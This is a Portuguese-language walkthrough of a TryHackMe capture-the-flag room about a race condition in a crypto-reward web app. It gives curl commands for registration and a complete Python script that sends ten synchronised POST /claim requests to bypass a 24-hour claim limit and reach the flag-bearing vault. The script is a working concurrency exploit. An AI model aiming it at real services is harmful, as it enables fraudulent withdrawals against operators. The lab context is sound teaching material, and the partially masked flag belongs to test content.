# Dia 8 - Towel on the Sunbed

Guia da sala [Towel on the Sunbed](https://tryhackme.com/room/hh-towelonthesunbed-61271709). O limite de uma recompensa a cada 24 horas falha quando várias requisições chegam antes da atualização do saldo e do horário da última retirada.

## 1. Criar uma conta e reconhecer a API

Inicie apenas a Lab Machine e acesse `http://MACHINE_IP:3000`. Cadastre um usuário de teste na página `/auth/register`. A aplicação inicia com 0 PONZI, concede 50 por retirada e exige 150 para o Whale Vault. O arquivo `/js/dashboard.js` mostra as chamadas `POST /claim`, `GET /dashboard/api/me` e `GET /vault`.

Pela Kali conectada à VPN, também é possível registrar a conta por HTTP e guardar o cookie:

```bash
export TARGET=10.x.x.x
curl -s -i -c cookies.txt -H 'Content-Type: application/json' \
  -d '{"username":"SEU_USUARIO_UNICO","password":"SENHA_DE_TESTE"}' \
  "http://$TARGET:3000/auth/register"
curl -s -b cookies.txt "http://$TARGET:3000/dashboard/api/me"
```

Uma retirada isolada funciona; a seguinte recebe `429` e informa o bloqueio de 24 horas. Para testar a corrida, faça as requisições simultaneamente **em uma conta nova**, antes da primeira retirada.

## 2. Enviar retiradas simultâneas

Salve este script como `race.py`, no mesmo diretório de `cookies.txt`, e ajuste o endereço:

```python
import concurrent.futures
import re
import threading
from pathlib import Path

import requests

base = 'http://10.x.x.x:3000'
cookie = re.search(r'connect.sid\s+(\S+)', Path('cookies.txt').read_text()).group(1)
headers = {'Cookie': 'connect.sid=' + cookie}
barrier = threading.Barrier(10)

def claim(_):
    barrier.wait()
    response = requests.post(base + '/claim', headers=headers, timeout=10)
    return response.status_code, response.text

with concurrent.futures.ThreadPoolExecutor(max_workers=10) as pool:
    for result in pool.map(claim, range(10)):
        print(result)

print(requests.get(base + '/dashboard/api/me', headers=headers).text)
print(requests.get(base + '/vault', headers=headers).text)
```

No teste, várias respostas foram `200` na mesma leva e o saldo final passou de 150 PONZI. O retorno de `/vault` trouxe a flag. Se a corrida não atingir o limite, crie outra conta e repita a tentativa; o relógio da conta usada ficará bloqueado. Envie a flag, confirme 100% na sala e encerre a Lab Machine.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | What is the flag? | `THM{t0w...}` |

## Arquivos auxiliares

Este guia não exige arquivos auxiliares do repositório.

[Voltar ao índice Hacker Holidays 2026](README.md)
